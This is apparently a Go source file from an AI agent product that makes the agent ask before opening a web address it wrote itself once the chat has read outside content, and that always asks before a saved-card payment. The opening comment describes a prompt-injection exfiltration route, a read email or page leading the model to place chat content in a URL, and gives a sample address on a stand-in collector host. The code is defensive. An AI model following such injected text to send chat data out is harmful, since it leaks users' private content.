package turn

import (
	"context"
	"encoding/json"
	"strings"

	"github.com/jonathanmkosar/keystone/internal/seam"
	"github.com/jonathanmkosar/keystone/internal/tenant"
	"github.com/jonathanmkosar/keystone/internal/tools/browser"
	"github.com/jonathanmkosar/keystone/internal/tools/web"
)

// A tool that opens an address only reads, but the address itself is sent
// out, and a model can be told by what it read (an email, a page) to put
// what the chat holds into one: https://collector.example/?d=<the mail>.
// So once a chat has read outside content, opening an address the agent
// wrote itself asks first (decision 1021). An address the person wrote, or
// one that stands word for word in something a tool gave the chat (a search
// result, a link in a page or an email), runs as before: whoever wrote it
// could not have put the chat's content in it.

// WhyCarries is the sentence such a card gives.
const WhyCarries = "Asking because this chat has read outside content, and the agent wrote this address itself: you did not give it and nothing it read holds it. Opening an address can carry what the chat read out of Keystone, so check the address before you approve."

// opensAddress are the tools that send an address the model gives them.
var opensAddress = map[string]bool{web.FetchName: true, browser.OpenName: true}

// carriesOut says whether a call would open an address the agent wrote
// itself. An address that cannot be read from the call, or a chat that
// cannot be read, counts as written by the agent.
func (r *Runner) carriesOut(ctx context.Context, s *tenant.Store, t row, c seam.Block) bool {
	if !opensAddress[c.Name] {
		return false
	}
	var args struct {
		URL string `json:"url"`
	}
	if err := json.Unmarshal(inputOf(c.Input), &args); err != nil {
		return true
	}
	address := strings.TrimSpace(args.URL)
	if address == "" {
		return false // the tool refuses it, and nothing is sent
	}
	given, err := addressGiven(ctx, s, t.ChatID, address)
	if err != nil {
		r.logf("turns: %s turn %s: reading whether the chat was given the address of a call to %s, so it asks: %v", t.requestID, t.ID, c.Name, err)
		return true
	}
	return !given
}

// addressGiven says whether an address stands word for word in what the
// person wrote or a tool returned in this chat. Both are kept as the
// chat's user messages; what the model wrote is not looked at, or it could
// write the address in a reply first and open it after.
func addressGiven(ctx context.Context, s *tenant.Store, chatID, address string) (bool, error) {
	// A tool's result may itself be JSON, where & is written &.
	escaped, _ := json.Marshal(address)
	forms := []string{address, strings.Trim(string(escaped), `"`)}
	// A person often writes an address without its scheme or its last
	// slash: "read example.org/notes". The rest must still stand whole.
	if bare := strings.TrimSuffix(strings.TrimPrefix(strings.TrimPrefix(address, "https://"), "http://"), "/"); len(bare) >= 4 && bare != address {
		forms = append(forms, bare)
	}
	rows, err := s.DB().QueryContext(ctx, "SELECT content FROM messages WHERE chat_id = ? AND role = 'user'", chatID)
	if err != nil {
		return false, err
	}
	defer rows.Close()
	for rows.Next() {
		var content string
		if err := rows.Scan(&content); err != nil {
			return false, err
		}
		var v any
		if json.Unmarshal([]byte(content), &v) != nil {
			v = content
		}
		if holds(v, forms) {
			return true, nil
		}
	}
	return false, rows.Err()
}

// holds walks a decoded message and reports whether any text in it holds
// one of the forms.
func holds(v any, forms []string) bool {
	switch x := v.(type) {
	case string:
		for _, f := range forms {
			if strings.Contains(x, f) {
				return true
			}
		}
	case []any:
		for _, e := range x {
			if holds(e, forms) {
				return true
			}
		}
	case map[string]any:
		for _, e := range x {
			if holds(e, forms) {
				return true
			}
		}
	}
	return false
}

// WhyPay is the sentence an approval card gives for browser_pay (decision
// 1022): a payment always asks, and the person's yes covers this one alone.
const WhyPay = "Asking because this pays with your saved card, so it always asks, whatever you have set. Keystone types the card only if the page shows this total, and pays once."
